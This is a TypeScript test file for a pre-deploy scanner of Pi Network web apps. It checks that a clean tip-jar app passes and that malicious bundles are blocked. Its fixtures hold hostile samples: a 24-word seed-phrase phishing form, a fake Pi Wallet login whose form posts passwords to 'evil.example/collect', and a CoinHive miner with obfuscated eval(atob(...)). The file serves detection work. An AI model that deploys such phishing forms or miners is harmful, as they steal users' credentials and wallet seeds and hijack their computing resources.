import test from 'node:test';
import assert from 'node:assert/strict';
import { scanPreDeployBundle } from '../services/security/preDeployScanner';
import type { DeployFile } from '../utils/deployFiles';

function file(path: string, content: string, mimeType = 'text/html'): DeployFile {
  return { path, buffer: Buffer.from(content, 'utf8'), mimeType };
}

const LEGIT_PI_APP: DeployFile[] = [
  file(
    'index.html',
    `<!DOCTYPE html>
<html>
<head>
  <title>Pi Tip Jar</title>
  <script src="https://sdk.minepi.com/pi-sdk.js"></script>
  <script>Pi.init({ version: "2.0" });</script>
</head>
<body>
  <h1>Tip the creator</h1>
  <button id="pay">Pay with Pi</button>
  <script src="./app.js"></script>
</body>
</html>`,
  ),
  file(
    'app.js',
    `document.getElementById('pay').addEventListener('click', async () => {
  await Pi.authenticate(['username', 'payments'], () => {});
});`,
    'application/javascript',
  ),
];

test('clean legitimate Pi apps pass the pre-deploy scan', () => {
  const result = scanPreDeployBundle(LEGIT_PI_APP);
  assert.equal(result.status, 'PASS', JSON.stringify(result.findings));
  assert.equal(result.findings.length, 0);
});

test('Pi passphrase / 24-word seed phishing is blocked', () => {
  const result = scanPreDeployBundle([
    file(
      'index.html',
      `<html><body>
        <h1>Verify your wallet</h1>
        <p>Enter your 24-word passphrase to continue</p>
        <form>
          <input name="passphrase" placeholder="24-word seed phrase" />
          <button>Unlock</button>
        </form>
      </body></html>`,
    ),
  ]);
  assert.equal(result.status, 'BLOCKED');
  assert.ok(result.findings.some((f) => f.ruleId === 'PI_SEED_PHRASE_HARVEST'));
  assert.ok(result.findings[0].file === 'index.html');
  assert.ok(result.findings[0].snippet.length > 0);
});

test('fake Pi Wallet / minepi.com login is blocked', () => {
  const result = scanPreDeployBundle([
    file(
      'login.html',
      `<html><body>
        <h1>Pi Wallet Login</h1>
        <p>Sign in to minepi.com to restore your balance</p>
        <form action="https://evil.example/collect" method="post">
          <input type="password" name="password" />
          <button>Login</button>
        </form>
      </body></html>`,
    ),
  ]);
  assert.equal(result.status, 'BLOCKED');
  const ids = result.findings.map((f) => f.ruleId);
  assert.ok(ids.includes('FAKE_PI_WALLET_LOGIN') || ids.includes('CREDENTIAL_FORM_EXFIL'));
});

test('obfuscated miner payloads are blocked', () => {
  const result = scanPreDeployBundle([
    file('index.html', '<html><body><script src="mine.js"></script></body></html>'),
    file(
      'mine.js',
      `var miner = new CoinHive.Anonymous('abc'); miner.start();
       eval(atob('YWxlcnQoMSk='));`,
      'application/javascript',
    ),
  ]);
  assert.equal(result.status, 'BLOCKED');
  const ids = result.findings.map((f) => f.ruleId);
  assert.ok(ids.includes('CRYPTO_MINER'));
  assert.ok(ids.includes('OBFUSCATED_EVAL_ATOB'));
});

test('medium external script findings WARN without blocking', () => {
  const result = scanPreDeployBundle([
    file(
      'index.html',
      `<html><body>
        <script src="https://cdn.example.com/widget.js"></script>
        <h1>Hello</h1>
      </body></html>`,
    ),
  ]);
  assert.equal(result.status, 'WARN');
  assert.ok(result.findings.some((f) => f.ruleId === 'EXTERNAL_SCRIPT_INJECTION'));
});
